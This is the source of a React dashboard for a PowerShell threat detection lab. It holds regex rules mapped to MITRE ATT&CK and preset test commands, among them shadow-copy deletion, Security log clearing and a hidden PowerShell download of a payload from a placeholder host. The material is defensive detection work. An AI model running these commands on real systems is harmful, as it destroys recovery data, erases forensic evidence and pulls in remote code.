import { useCallback, useEffect, useState } from 'react'
import './App.css'

type Verdict = 'CRITICAL' | 'HIGH' | 'BENIGN'
type LogEntry = {
  id: string
  timestamp: string
  pid: number | null
  context?: string
  user: string
  command: string
  score: number
  verdict: Verdict
  mitre: string
  action: string
  details: string
  source?: 'DEMO SAMPLE' | 'WINDOWS EVENT LOG' | 'FILE BEHAVIOR' | 'LOCAL API ANALYSIS' | 'LOCAL RULE ANALYSIS'
}
type Incident = { id: number; timestamp: string; computer: string; source: string; verdict: string; score: number; explanation: string; evidence: string }
type Finding = {
  score: number
  verdict: Verdict
  category: string
  technique: string
  mitre: string
  details: string
  indicators: string[]
}
type Preset = { label: string; kind: 'threat' | 'safe'; command: string; description: string }

const DETECTION_RULES: Array<{
  pattern: RegExp
  score: number
  category: string
  label: string
  technique: string
  mitre: string
  details: string
  indicator: string
}> = [
  { pattern: /\bvssadmin(?:\.exe)?\b.*(?:\bdelete\s+shadows\b|\bresize\s+shadowstorage\b)|\bwmic\b.*shadowcopy.*delete/i, score: 98, category: 'RECOVERY INHIBITION', label: 'Recovery inhibition', technique: 'Shadow copy deletion', mitre: 'T1490', details: 'Potential attempt to inhibit recovery by deleting shadow copies.', indicator: 'shadow-copy deletion' },
  { pattern: /\bwevtutil(?:\.exe)?\b.*\b(cl|clear-log)\b|\bclear-eventlog\b/i, score: 94, category: 'DEFENSE EVASION', label: 'Event log clearing', technique: 'Clear Windows event logs', mitre: 'T1070.001', details: 'Potential event-log clearing that may remove forensic evidence.', indicator: 'event-log clearing' },
  { pattern: /\bset-mppreference\b.*\bDisableRealtimeMonitoring\s+\$true\b/i, score: 96, category: 'DEFENSE IMPAIRMENT', label: 'Defender tampering', technique: 'Disable or modify security tools', mitre: 'T1562.001', details: 'Potential attempt to disable Microsoft Defender real-time monitoring; verify administrative intent.', indicator: 'Defender real-time protection disabled' },
  { pattern: /\b(reg(?:\.exe)?\s+add|new-itemproperty|set-itemproperty)\b.*\\software\\microsoft\\windows\\currentversion\\run(?:once)?\b/i, score: 82, category: 'PERSISTENCE', label: 'Registry Run / RunOnce', technique: 'Registry Run Keys / Startup Folder', mitre: 'T1547.001', details: 'A command writes to a Windows Run or RunOnce startup key; validate the executable and change authorization.', indicator: 'Run or RunOnce registry persistence' },
  { pattern: /\bschtasks(?:\.exe)?\b.*\/create\b/i, score: 78, category: 'PERSISTENCE', label: 'Scheduled task creation', technique: 'Scheduled Task', mitre: 'T1053.005', details: 'Scheduled task creation can establish persistence; inspect the task action, trigger and creator.', indicator: 'scheduled task creation' },
  { pattern: /\bcertutil(?:\.exe)?\b.*-urlcache\b.*-f\b/i, score: 82, category: 'REMOTE CONTENT RETRIEVAL', label: 'Certutil retrieval', technique: 'Ingress tool transfer', mitre: 'T1105', details: 'Certutil URL cache retrieval can download remote content; inspect the source and resulting file.', indicator: 'certutil remote file retrieval' },
  { pattern: /\b(downloadstring|downloadfile|invoke-webrequest|start-bitstransfer)\b|net\.webclient/i, score: 68, category: 'REMOTE CONTENT RETRIEVAL', label: 'Remote content retrieval', technique: 'Ingress tool transfer', mitre: 'T1105', details: 'Remote content retrieval can be legitimate; inspect destination and execution context.', indicator: 'remote content retrieval' },
  { pattern: /-encodedcommand|(?:^|\s)-enc(?:\s|$)|executionpolicy\s+bypass/i, score: 72, category: 'OBFUSCATION / POLICY BYPASS', label: 'Encoded / bypass arguments', technique: 'Obfuscated files or information', mitre: 'T1027', details: 'Encoded or policy-bypass arguments merit review but are not proof of malware.', indicator: 'encoded or bypass argument' },
  { pattern: /\b(start-process|invoke-expression|\biex\b)\b/i, score: 60, category: 'DYNAMIC EXECUTION', label: 'Dynamic execution', technique: 'Command and scripting interpreter', mitre: 'T1059.001', details: 'Dynamic execution can hide intent; review the full command chain.', indicator: 'dynamic execution' },
  { pattern: /(?=.*\b(remove-item|del|erase)\b)(?=.*(?:-recurse|\\windows\\|\\system32\\))/is, score: 75, category: 'DESTRUCTIVE FILE OPERATION', label: 'Recursive / sensitive deletion', technique: 'Potential file deletion', mitre: 'Review required', details: 'Recursive deletion or deletion of a sensitive path needs investigation.', indicator: 'recursive or sensitive-path deletion' },
  { pattern: /-windowstyle\s+hidden|(?:^|\s)-w\s+hidden/i, score: 60, category: 'SUSPICIOUS EXECUTION', label: 'Hidden execution', technique: 'Hidden PowerShell window', mitre: 'Review required', details: 'Hidden execution is suspicious in some contexts, but also has legitimate uses.', indicator: 'hidden window' },
]

const presets: Preset[] = [
  { label: 'Shadow copy deletion', kind: 'threat', command: 'vssadmin.exe delete shadows /all /quiet', description: 'Recovery inhibition behavior often associated with ransomware.' },
  { label: 'Clear security log', kind: 'threat', command: 'wevtutil.exe cl Security', description: 'Potential defense evasion by clearing a Windows event log.' },
  { label: 'Remote script download', kind: 'threat', command: 'powershell -nop -w hidden -c (New-Object Net.WebClient).DownloadString("http://example.invalid/payload.ps1")', description: 'Hidden PowerShell and remote script retrieval indicators.' },
  { label: 'Encoded command', kind: 'threat', command: 'powershell.exe -EncodedCommand SQBFAFgA', description: 'Encoded PowerShell can obscure intent and needs further inspection.' },
  { label: 'Inspect processes', kind: 'safe', command: 'Get-Process | Where-Object {$_.CPU -gt 10}', description: 'Common administrative process query.' },
  { label: 'List running services', kind: 'safe', command: "Get-Service | Where-Object {$_.Status -eq 'Running'}", description: 'Common administrative service query.' },
  { label: 'Read recent system events', kind: 'safe', command: 'Get-WinEvent -LogName System -MaxEvents 10', description: 'Reads recent system events without clearing logs.' },
]

const initialLogs: LogEntry[] = []

function analyzeCommand(raw: string): Finding {
  const command = raw.trim()
  if (!command) {
    return {
      score: 0,
      verdict: 'BENIGN',
      category: 'EMPTY INPUT',
      technique: 'No command supplied',
      mitre: '—',
      details: 'No command text was supplied for analysis.',
      indicators: [],
    }
  }



  const matches = DETECTION_RULES.filter((rule) => rule.pattern.test(command))
  if (matches.length === 0) {
    return {
      score: 5,
      verdict: 'BENIGN',
      category: 'LOW-RISK / UNMATCHED',
      technique: 'No mapped technique',
      mitre: '—',
      details: 'No configured rule matched. This is not proof that the command is safe.',
      indicators: [],
    }
  }

  const strongest = matches.reduce((best, current) => current.score > best.score ? current : best)
  const score = Math.max(...matches.map((rule) => rule.score))
  const verdict: Verdict = score >= 90 ? 'CRITICAL' : score >= 60 ? 'HIGH' : 'BENIGN'
  return {
    score,
    verdict,
    category: strongest.category,
    technique: strongest.technique,
    mitre: strongest.mitre,
    details: [...new Set(matches.map((rule) => rule.details))].join(' '),
    indicators: [...new Set(matches.map((rule) => rule.indicator))],
  }
}


function App() {
  const [activeTab, setActiveTab] = useState<'overview' | 'evaluator' | 'telemetry' | 'architecture' | 'analytics' | 'incidents'>('overview')
  const [sidebarOpen, setSidebarOpen] = useState(false)
  const [commandInput, setCommandInput] = useState(presets[0].command)
  const [result, setResult] = useState<Finding>(() => analyzeCommand(presets[0].command))
  const [logs, setLogs] = useState<LogEntry[]>(initialLogs)
  const [filter, setFilter] = useState<'ALL' | Verdict>('ALL')
  const [notice, setNotice] = useState('Local analysis mode · commands are analyzed as text and never executed')
  const [apiBase, setApiBase] = useState('https://sentinelps-production.up.railway.app')
  const [apiToken, setApiToken] = useState('')
  const [apiStatus, setApiStatus] = useState('Not connected')
  const [apiConnected, setApiConnected] = useState(false)
  const [apiBusy, setApiBusy] = useState(false)
  const [backupBusy, setBackupBusy] = useState(false)
  const [backupStatus, setBackupStatus] = useState('Backups contain endpoint telemetry; store them securely.')
  const [backendAnalysisBusy, setBackendAnalysisBusy] = useState(false)
  const [backendAnalysisStatus, setBackendAnalysisStatus] = useState('Live Railway API demo is available without sharing a secret token.')
  const [apiSummary, setApiSummary] = useState<{total:number;critical:number;high:number;benign:number;file_behavior:{total:number;critical:number;high:number;benign:number}} | null>(null)
  const [incidents, setIncidents] = useState<Incident[]>([])
  const [mlCommand, setMlCommand] = useState('Get-Service')
  const [mlStatus, setMlStatus] = useState('Train the optional baseline model on the backend to enable ML analysis.')
  const [mlBusy, setMlBusy] = useState(false)

  const runAnalysis = (value = commandInput) => {
    const finding = analyzeCommand(value)
    setCommandInput(value)
    setResult(finding)
    const isThreat = finding.verdict !== 'BENIGN'
    setNotice(isThreat
      ? 'Local preview only: a rule matched this text. This result was not sent to the backend and is not endpoint telemetry.'
      : 'Local preview only: no configured browser rule matched. This result was not saved as endpoint telemetry.')
    setActiveTab('evaluator')
  }

  const connectLocalApi = useCallback(async (silent = false) => {
    const base = apiBase.trim().replace(/\/$/, '')
    const token = apiToken.trim()
    if (!base || !token) {
      if (!silent) setApiStatus('Enter the live API URL and bearer token')
      return
    }
    if (!silent) {
      setApiBusy(true)
      setApiStatus('Connecting to live telemetry…')
    }
    try {
      const health = await fetch(`${base}/health`)
      if (!health.ok) throw new Error('Health check failed')
      const headers = { Authorization: `Bearer ${token}` }
      const [summaryResponse, eventsResponse, behaviorResponse, incidentsResponse] = await Promise.all([
        fetch(`${base}/api/summary`, { headers }),
        fetch(`${base}/api/events?limit=100`, { headers }),
        fetch(`${base}/api/behavior/events?limit=100`, { headers }),
        fetch(`${base}/api/incidents?limit=100`, { headers }),
      ])
      const protectedResponses = [summaryResponse, eventsResponse, behaviorResponse, incidentsResponse]
      if (protectedResponses.some((response) => response.status === 401)) throw new Error('Token rejected. Check the collector/API token.')
      if (protectedResponses.some((response) => response.status === 503)) throw new Error('Protected API is unavailable. Check the Railway API token configuration.')
      if (protectedResponses.some((response) => !response.ok)) throw new Error('API request failed')
      const summary = await summaryResponse.json()
      const payload = await eventsResponse.json()
      const behaviorPayload = await behaviorResponse.json()
      const incidentPayload = await incidentsResponse.json()
      setIncidents(incidentPayload.incidents ?? [])
      setApiSummary(summary)
      const liveLogs: LogEntry[] = payload.events.map((event: {
        id:number; timestamp:string; computer:string; username:string; windows_event_id:number;
        command_text:string; score:number; verdict:Verdict; mitre:string; details:string;
      }) => ({
        id: `API-${event.id}`,
        timestamp: event.timestamp,
        pid: null,
        context: `Windows Event ID ${event.windows_event_id}`,
        user: `${event.computer}\\\\${event.username}`,
        command: event.command_text,
        score: event.score,
        verdict: event.verdict,
        mitre: event.mitre,
        action: event.verdict === 'BENIGN' ? 'MONITOR ONLY' : 'ALERT · REVIEW',
        details: event.details,
        source: 'WINDOWS EVENT LOG',
      }))
      const fileLogs: LogEntry[] = (behaviorPayload.events ?? []).map((event: {
        id: number; timestamp: string; computer: string; event_type: string;
        path: string; extension: string; size_bytes: number; score: number;
        verdict: Verdict; explanation: string;
      }) => ({
        id: `FILE-${event.id}`,
        timestamp: event.timestamp,
        pid: null,
        context: `File metadata · ${event.event_type} · ${event.extension || 'no extension'} · ${event.size_bytes} bytes`,
        user: event.computer,
        command: event.path,
        score: event.score,
        verdict: event.verdict,
        mitre: '—',
        action: event.verdict === 'BENIGN' ? 'MONITOR ONLY' : 'ALERT · REVIEW',
        details: event.explanation,
        source: 'FILE BEHAVIOR',
      }))
      const combinedLogs = [...liveLogs, ...fileLogs]
        .sort((left, right) => Date.parse(right.timestamp) - Date.parse(left.timestamp))
        .slice(0, 100)
      setLogs(combinedLogs)
      setApiConnected(true)
      if (!silent) {
        setApiStatus(`LIVE · ${liveLogs.length} PowerShell + ${fileLogs.length} file events · auto-refresh every 10s`)
        setNotice('Connected to live Railway telemetry. Alerts are detections only; no endpoint response is performed.')
      }
    } catch (error) {
      const message = error instanceof Error ? error.message : 'Connection failed'
      setApiConnected(false)
      setApiStatus(silent ? `Connection lost · ${message}` : message)
    } finally {
      if (!silent) setApiBusy(false)
    }
  }, [apiBase, apiToken])

  useEffect(() => {
    if (!apiConnected) return
    const timer = window.setInterval(() => { void connectLocalApi(true) }, 10_000)
    return () => window.clearInterval(timer)
  }, [apiConnected, connectLocalApi])

  const downloadDatabaseBackup = async () => {
    const base = apiBase.trim().replace(/\/$/, '')
    const token = apiToken.trim()
    if (!base || !token) { setBackupStatus('Connect with the bearer token before downloading a backup.'); return }
    setBackupBusy(true)
    setBackupStatus('Creating a consistent SQLite snapshot…')
    try {
      const response = await fetch(base + '/api/backup', { headers: { Authorization: 'Bearer ' + token } })
      if (!response.ok) throw new Error(response.status === 401 ? 'Token rejected. Reconnect with the correct API token.' : 'Backup export failed (' + response.status + ').')
      const blob = await response.blob()
      const url = URL.createObjectURL(blob)
      const link = document.createElement('a')
      link.href = url
      link.download = 'sentinelps-backup-' + new Date().toISOString().replace(/[:.]/g, '-') + '.sqlite3'
      document.body.appendChild(link)
      link.click()
      link.remove()
      URL.revokeObjectURL(url)
      setBackupStatus('Backup downloaded. Keep this file private; it contains endpoint telemetry.')
    } catch (error) {
      setBackupStatus(error instanceof Error ? error.message : 'Backup export failed.')
    } finally { setBackupBusy(false) }
  }

  const runBackendAnalysis = async () => {
    const base = apiBase.trim().replace(/\/$/, '')
    const token = apiToken.trim()
    if (!base) {
      setBackendAnalysisStatus('The live API URL is missing.')
      return
    }

    setBackendAnalysisBusy(true)
    setBackendAnalysisStatus('Sending command text to the live Railway detection API…')
    try {
      const endpoint = token ? '/api/analyze' : '/api/demo/analyze'
      const headers: Record<string, string> = { 'Content-Type': 'application/json' }
      if (token) headers.Authorization = 'Bearer ' + token
      const response = await fetch(base + endpoint, {
        method: 'POST',
        headers,
        body: JSON.stringify({ command: commandInput }),
      })
      const payload = await response.json() as { detail?: string; finding?: Finding; analysis_mode?: string; command_executed?: boolean }
      if (!response.ok || !payload.finding) throw new Error(payload.detail || 'Live backend analysis failed')

      const finding = payload.finding
      setResult(finding)
      setBackendAnalysisStatus('LIVE API analysis complete · ' + finding.verdict + ' · score ' + finding.score + ' · preview only, not persisted as endpoint telemetry')
      setNotice('Railway FastAPI analyzed the command text. It was not executed or persisted as an endpoint event.')
      setActiveTab('evaluator')
    } catch (error) {
      setBackendAnalysisStatus(error instanceof Error ? error.message : 'Live backend analysis failed')
    } finally {
      setBackendAnalysisBusy(false)
    }
  }

  const runMlAnalysis = async () => {
    const base = apiBase.trim().replace(/\/$/, '')
    if (!apiToken.trim()) { setMlStatus('Connect the local API with a bearer token first.'); return }
    setMlBusy(true)
    setMlStatus('Running optional ML baseline…')
    try {
      const response = await fetch(base + '/api/ml/analyze', {
        method: 'POST',
        headers: { Authorization: 'Bearer ' + apiToken.trim(), 'Content-Type': 'application/json' },
        body: JSON.stringify({ command: mlCommand }),
      })
      const payload = await response.json()
      if (!response.ok) throw new Error(payload.detail || 'ML request failed')
      setMlStatus('Prediction: ' + payload.prediction + ' · confidence ' + payload.model_confidence + '. ' + payload.warning)
    } catch (error) {
      setMlStatus(error instanceof Error ? error.message : 'ML analysis failed')
    } finally { setMlBusy(false) }
  }

  const filteredLogs = logs.filter((log) => filter === 'ALL' || log.verdict === filter)
  const eventBreakdown = {
    total: logs.length,
    critical: logs.filter((log) => log.verdict === 'CRITICAL').length,
    high: logs.filter((log) => log.verdict === 'HIGH').length,
    benign: logs.filter((log) => log.verdict === 'BENIGN').length,
    powershell: logs.filter((log) => log.source === 'WINDOWS EVENT LOG').length,
    files: logs.filter((log) => log.source === 'FILE BEHAVIOR').length,
    techniques: Array.from(new Set(logs.map((log) => log.mitre).filter((mitre) => mitre && mitre !== '—')))
      .map((mitre) => ({ mitre, count: logs.filter((log) => log.mitre === mitre).length }))
      .sort((left, right) => right.count - left.count)
      .slice(0, 6),
  }

  return (
    <div className="app-shell">
      <header className="topbar">
        <button className="mobile-menu-toggle" onClick={() => setSidebarOpen((open) => !open)} aria-label="Toggle navigation" aria-expanded={sidebarOpen}>☰</button>
        <div className="brand">
          <div className="brand-mark" aria-label="SentinelPS key logo"><svg className="brand-key-icon" viewBox="0 0 32 32" aria-hidden="true"><circle cx="10" cy="11" r="6" fill="none" stroke="currentColor" strokeWidth="2.4"/><circle cx="10" cy="11" r="2" fill="none" stroke="currentColor" strokeWidth="1.8"/><path d="M14.5 15.5 27 28m-4-4 3-3m-7-1 3-3" fill="none" stroke="currentColor" strokeWidth="2.4" strokeLinecap="round" strokeLinejoin="round"/></svg></div>
          <div>
            <div className="brand-title">Sentinel<span>PS</span></div>
            <div className="brand-subtitle">POWERSHELL THREAT DETECTION LAB</div>
          </div>
        </div>
        <div className="topbar-right">
          <span className="demo-pill"><i /> {apiConnected ? "LIVE TELEMETRY" : "API DISCONNECTED"}</span>
          <span className="model-tag">HEURISTIC ENGINE · v1.0</span>
        </div>
      </header>

      <div className="workspace-shell">
        <aside className={`sidebar ${sidebarOpen ? 'mobile-open' : ''}`} aria-label="Primary navigation">
          <div className="sidebar-section-label">WORKSPACE</div>
          {([
            ['overview', '▦', 'Overview'],
            ['evaluator', '⌘', 'Command evaluator'],
            ['telemetry', '≋', 'Telemetry logs'],
            ['incidents', '◷', 'Incident timeline'],
            ['analytics', '▥', 'Rule analytics'],
            ['architecture', '◇', 'Pipeline architecture'],
          ] as const).map(([key, icon, label]) => (
            <button key={key} className={`sidebar-link ${activeTab === key ? 'active' : ''}`} onClick={() => { setActiveTab(key); setSidebarOpen(false) }} title={label} aria-current={activeTab === key ? 'page' : undefined}>
              <span className="sidebar-icon">{icon}</span><span className="sidebar-label">{label}</span>
            </button>
          ))}
          <div className="sidebar-bottom">
            <span className="sidebar-section-label">SYSTEM</span>
            <div className="sidebar-status"><i /> <span className="sidebar-label">{apiConnected ? "Live API connected" : "Waiting for API connection"}</span></div>
          </div>
        </aside>
        <main className="main">
        {activeTab === 'overview' && <>
        <section className="page-heading">
          <div>
            <div className="eyebrow"><span className="eyebrow-line" /> SECURITY OPERATIONS CENTER</div>
            <h1>PowerShell Threat <span>Detection Pipeline</span></h1>
            <p>Inspect PowerShell command patterns, review risk signals, and investigate local endpoint telemetry.</p>
          </div>
          <div className="status-card"><span className="status-dot" /><div><strong>{apiConnected ? "LIVE TELEMETRY CONNECTED" : "API CONNECTION REQUIRED"}</strong><small>{apiConnected ? "Showing events received by the backend" : "Connect the backend to load real endpoint data"}</small></div></div>
        </section>

        <section className="metrics-grid" aria-label="Live telemetry summary">
          <Metric label="PowerShell events" value={apiConnected && apiSummary ? String(apiSummary.total).padStart(2, '0') : '—'} icon="▤" tone="cyan" detail={apiConnected ? "Backend records" : "Connect API to load"} />
          <Metric label="Critical alerts" value={apiConnected && apiSummary ? String(apiSummary.critical).padStart(2, '0') : '—'} icon="⚠" tone="red" detail={apiConnected ? "Requires investigation" : "No live data loaded"} />
          <Metric label="High-risk alerts" value={apiConnected && apiSummary ? String(apiSummary.high).padStart(2, '0') : '—'} icon="⌁" tone="amber" detail={apiConnected ? "Analyst review" : "No live data loaded"} />
          <Metric label="File events" value={apiConnected && apiSummary ? String(apiSummary.file_behavior.total).padStart(2, '0') : '—'} icon="✓" tone="green" detail={apiConnected ? "Metadata telemetry" : "Connect API to load"} />
        </section>
        </>}

        {activeTab === 'overview' && <>
        <section className="panel api-connect-panel">
          <PanelHeader eyebrow="LOCAL BACKEND / OPTIONAL" title="Connect real endpoint telemetry" meta="READ-ONLY API" />
          <div className="api-connect-body">
            <div className="api-fields">
              <label>API URL<input value={apiBase} onChange={(event) => setApiBase(event.target.value)} placeholder="http://127.0.0.1:8000" /></label>
              <label>Bearer token<input type="password" value={apiToken} onChange={(event) => setApiToken(event.target.value)} placeholder="Paste the live Railway API token" autoComplete="off" /></label>
              <button className="primary-btn" onClick={() => void connectLocalApi()} disabled={apiBusy}>{apiBusy ? 'Connecting…' : 'Connect & load events'}</button>
            </div>
            <div className="api-status-line"><span className={(apiStatus.startsWith('Connected') || apiStatus.startsWith('LIVE')) ? 'api-status-dot connected' : 'api-status-dot'} />{apiStatus}</div>
            <div className="api-backup-row"><button className="primary-btn" onClick={() => void downloadDatabaseBackup()} disabled={backupBusy || !apiToken.trim()}>{backupBusy ? 'Preparing backup…' : 'Download secure DB backup'}</button><span className="api-backup-status">{backupStatus}</span></div>
            {apiSummary && <div className="api-summary"><span>PowerShell events <b>{apiSummary.total}</b></span><span>PS critical <b>{apiSummary.critical}</b></span><span>PS high <b>{apiSummary.high}</b></span><span>File events <b>{apiSummary.file_behavior.total}</b></span><span>File alerts <b>{apiSummary.file_behavior.critical + apiSummary.file_behavior.high}</b></span></div>}
            <p className="api-help">Connect to the live Railway API using the bearer token, then run scripts/Collect-SentinelPS.ps1 on an authorized Windows machine. Live telemetry refreshes every 10 seconds. The collector reads Event ID 4104 only; it does not execute commands or block processes.</p>
          </div>
        </section>
        <section className="overview-shortcuts">
          <button className="overview-shortcut panel" onClick={() => setActiveTab('evaluator')}><span>⌘</span><strong>Command evaluator</strong><small>Inspect suspicious PowerShell commands</small><b>OPEN WORKSPACE ↗</b></button>
          <button className="overview-shortcut panel" onClick={() => setActiveTab('telemetry')}><span>≋</span><strong>Telemetry logs</strong><small>Review recorded event activity</small><b>OPEN WORKSPACE ↗</b></button>
          <button className="overview-shortcut panel" onClick={() => setActiveTab('incidents')}><span>◷</span><strong>Incident timeline</strong><small>Investigate events and evidence</small><b>OPEN WORKSPACE ↗</b></button>
        </section>
        </>}

        {activeTab === 'evaluator' && (
          <div className="content-grid">
            <section className="panel command-panel">
              <PanelHeader eyebrow="01 / INPUT" title="Command evaluator" meta="BROWSER / API RULES" />
              <div className="panel-body">
                <label htmlFor="command" className="field-label">PowerShell command line</label>
                <div className="terminal-input">
                  <div className="terminal-top"><span className="terminal-lights"><i /><i /><i /></span><span>PS · COMMAND INSPECTOR</span><span className="terminal-live">READY</span></div>
                  <div className="input-wrap"><span className="prompt">PS&gt;</span><textarea id="command" value={commandInput} onChange={(event) => setCommandInput(event.target.value)} rows={4} placeholder="Paste a PowerShell command for analysis…" spellCheck={false} /></div>
                </div>
                <div className="input-actions">
                  <span className="muted">{commandInput.length} characters</span>
                  <div className="analysis-actions">
                    <button className="primary-btn" onClick={() => runAnalysis()}><span>⌕</span> Analyze locally</button>
                    <button className="secondary-btn" onClick={runBackendAnalysis} disabled={backendAnalysisBusy}>{backendAnalysisBusy ? 'Analyzing…' : 'Analyze with live API'}</button>
                  </div>
                </div>
                <p className="analysis-api-status" role="status">{backendAnalysisStatus}</p>
                <div className="section-divider"><span>QUICK TEST CASES</span><i /></div>
                <div className="preset-list">
                  {presets.map((preset) => (
                    <button className="preset" key={preset.label} onClick={() => runAnalysis(preset.command)}>
                      <span className={`preset-icon ${preset.kind}`}>{preset.kind === 'threat' ? '!' : '✓'}</span>
                      <span className="preset-copy"><strong>{preset.label}</strong><small>{preset.description}</small></span>
                      <span className="preset-arrow">↗</span>
                    </button>
                  ))}
                </div>
              </div>
            </section>

            <div className="right-stack">
              <section className="panel result-panel">
                <PanelHeader eyebrow="02 / ASSESSMENT" title="Detection result" meta="RULE MATCH" />
                <div className="panel-body">
                  <div className={`verdict-card ${result.verdict.toLowerCase()}`}>
                    <div className="verdict-top"><span className="verdict-icon">{result.verdict === 'BENIGN' ? '✓' : '!'}</span><span className="verdict-label">{result.verdict === 'BENIGN' ? 'LOW RISK' : `${result.verdict} RISK`}</span><span className="score-label">RISK SCORE</span></div>
                    <div className="score-row"><strong>{result.score}<small>/100</small></strong><div className="score-track"><i style={{ width: `${result.score}%` }} /></div></div>
                    <h3>{result.category}</h3><p>{result.details}</p>
                  </div>
                  <div className="result-details">
                    <Detail label="Technique" value={result.technique} />
                    <Detail label="MITRE ATT&CK" value={result.mitre} mono />
                    <Detail label="Rule signals" value={result.indicators.length ? result.indicators.join(', ') : 'No high-risk indicators'} />
                  </div>
                  <div className="disclaimer"><span>ⓘ</span><p>This is a demonstration ruleset, not a trained ML model. A low score does not prove a command is safe.</p></div>
                </div>
              </section>
              <section className="panel response-panel">
                <PanelHeader eyebrow="03 / ANALYST WORKFLOW" title="Human-reviewed response" meta="NO AUTOMATED ACTIONS" />
                <div className="panel-body">
                  <div className="response-state"><span className={result.verdict === 'BENIGN' ? 'state-green' : 'state-red'}>{result.verdict === 'BENIGN' ? '●' : '▲'}</span><div><strong>{result.verdict === 'BENIGN' ? 'No configured rule matched' : 'Analyst review required'}</strong><small>{result.verdict === 'BENIGN' ? 'Continue monitoring and validate context in your environment.' : 'Validate the host, user, source and event context before deciding on a response.'}</small></div></div>
                  <div className="notice-line">{notice}</div>
                  <div className="disclaimer"><span>ⓘ</span><p>SentinelPS never executes submitted commands, terminates processes, quarantines files, or modifies endpoints.</p></div>
                </div>
              </section>
            </div>
          </div>
        )}

        {activeTab === 'telemetry' && (
          <section className="panel">
            <PanelHeader eyebrow="LIVE SESSION / EVENTS" title="Telemetry & response log" meta={`${filteredLogs.length} EVENTS`} />
            <div className="table-tools"><div className="filter-group">{(['ALL', 'CRITICAL', 'HIGH', 'BENIGN'] as const).map((value) => <button key={value} onClick={() => setFilter(value)} className={`filter-btn ${filter === value ? 'selected' : ''}`}>{value}</button>)}</div><button className="secondary-btn" onClick={() => { setLogs([]); setNotice('Telemetry cleared for this browser session.') }}>Clear session log</button></div>
            <div className="table-wrap"><table><thead><tr><th>EVENT / TIME</th><th>SOURCE</th><th>COMMAND</th><th>RISK</th><th>MITRE ID</th><th>RESPONSE</th></tr></thead><tbody>{filteredLogs.map((log) => <tr key={log.id}><td><strong className="log-id">{log.id}</strong><small className="table-sub">{log.timestamp}</small></td><td><span className={log.source && log.source !== 'DEMO SAMPLE' ? 'source-badge source-live' : 'source-badge source-demo'}>{log.source ?? 'DEMO SAMPLE'}</span></td><td><code className="command-cell">{log.command}</code><small className="table-sub">{log.user} · {log.context ?? (log.pid !== null && log.pid > 0 ? `PID ${log.pid}` : 'NO PROCESS CONTEXT')}</small></td><td><span className={`risk-badge ${log.verdict.toLowerCase()}`}>{log.verdict} · {log.score}</span></td><td><code>{log.mitre}</code></td><td><span className={log.verdict === 'BENIGN' ? 'action-safe' : 'action-block'}>{log.action}</span><small className="table-sub">{log.details}</small></td></tr>)}</tbody></table>{filteredLogs.length === 0 && <div className="empty-state">No events match this filter.</div>}</div>
          </section>
        )}

        {activeTab === 'architecture' && (
          <section className="panel architecture-panel">
            <PanelHeader eyebrow="SYSTEM DESIGN" title="Four-stage detection pipeline" meta="REFERENCE ARCHITECTURE" />
            <div className="architecture-grid">
              <Stage number="01" icon="⌘" title="Command collection" description="Collect PowerShell command-line telemetry from approved endpoint logging sources." tags={['Script Block Logging', 'Event forwarding']} />
              <Stage number="02" icon="⌕" title="Normalization" description="Normalize whitespace, tokenize arguments, and extract suspicious behavior indicators." tags={['Tokenization', 'Feature extraction']} />
              <Stage number="03" icon="◈" title="Risk assessment" description="Evaluate explainable rules or a separately trained and validated model against features." tags={['Rules / ML model', 'Risk score']} />
              <Stage number="04" icon="⛨" title="Response & audit" description="Record alerts for human review and preserve evidence for investigation. No endpoint response is performed." tags={['Manual review', 'Evidence log']} />
            </div>
            <div className="architecture-note"><strong>Current implementation status</strong><p>The local FastAPI service accepts read-only PowerShell Event ID 4104 telemetry and metadata-only file activity, persists events in SQLite, and exposes a unified incident timeline. Rule analysis is explainable; the optional ML baseline must be trained locally. No endpoint blocking, process termination, quarantine, or live SOAR connector is implemented.</p></div>
          </section>
        )}

        {activeTab === 'incidents' && (
          <section className="panel">
            <PanelHeader eyebrow="INVESTIGATION / EVIDENCE" title="Unified incident timeline" meta={String(incidents.length) + " EVENTS"} />
            <div className="table-tools">
              <p className="api-help">Windows PowerShell events and file-change metadata are ordered by timestamp. Demo fixtures are not shown as live incidents.</p>
              <button className="secondary-btn" onClick={() => {
                const report = { generatedAt: new Date().toISOString(), source: 'SentinelPS local API', incidentCount: incidents.length, incidents }
                const blob = new Blob([JSON.stringify(report, null, 2)], { type: 'application/json' })
                const url = URL.createObjectURL(blob)
                const link = document.createElement('a')
                link.href = url
                link.download = 'sentinelps-incident-report.json'
                link.click()
                URL.revokeObjectURL(url)
              }} disabled={incidents.length === 0}>Export incident report (JSON)</button>
            </div>
            <div className="table-wrap"><table><thead><tr><th>TIME</th><th>SOURCE</th><th>HOST</th><th>SEVERITY</th><th>EVIDENCE</th><th>EXPLANATION</th></tr></thead><tbody>
              {incidents.map((incident, index) => <tr key={index}><td>{incident.timestamp}</td><td>{incident.source === 'powershell' ? 'WINDOWS EVENT LOG' : 'FILE METADATA'}</td><td>{incident.computer}</td><td><span className={'risk-badge ' + incident.verdict.toLowerCase()}>{incident.verdict} · {incident.score}</span></td><td><code className="command-cell">{incident.evidence}</code></td><td>{incident.explanation}</td></tr>)}
            </tbody></table>{incidents.length === 0 && <div className="empty-state">No API incidents loaded. Start the local backend and connect above.</div>}</div>
          </section>
        )}

        {activeTab === 'analytics' && (
          <div className="analytics-grid">
            <section className="panel"><PanelHeader eyebrow="LIVE TELEMETRY / BREAKDOWN" title="Event risk analytics" meta={apiConnected ? "LIVE API DATA" : "WAITING FOR API"} /><div className="panel-body bars">
              <div className="api-summary"><span>Total events <b>{eventBreakdown.total}</b></span><span>Critical <b>{eventBreakdown.critical}</b></span><span>High <b>{eventBreakdown.high}</b></span><span>Benign <b>{eventBreakdown.benign}</b></span></div>
              {eventBreakdown.total > 0 ? <>
                {[
                  { label: 'Critical alerts', count: eventBreakdown.critical },
                  { label: 'High-risk events', count: eventBreakdown.high },
                  { label: 'Benign events', count: eventBreakdown.benign },
                  { label: 'PowerShell Event Log', count: eventBreakdown.powershell },
                  { label: 'File behavior events', count: eventBreakdown.files },
                ].map((item) => <div className="bar-item" key={item.label}><div><strong>{item.label}</strong><span>{item.count} events</span></div><div className="bar-track"><i style={{ width: `${Math.round(item.count / eventBreakdown.total * 100)}%` }} /></div><small>{Math.round(item.count / eventBreakdown.total * 100)}% of loaded events</small></div>)}
              </> : <div className="empty-state">{apiConnected ? 'No endpoint events have been received yet. Start the Windows collectors to populate live analytics.' : 'Connect the Railway API to load real event analytics. No demo values are displayed.'}</div>}
            </div></section>
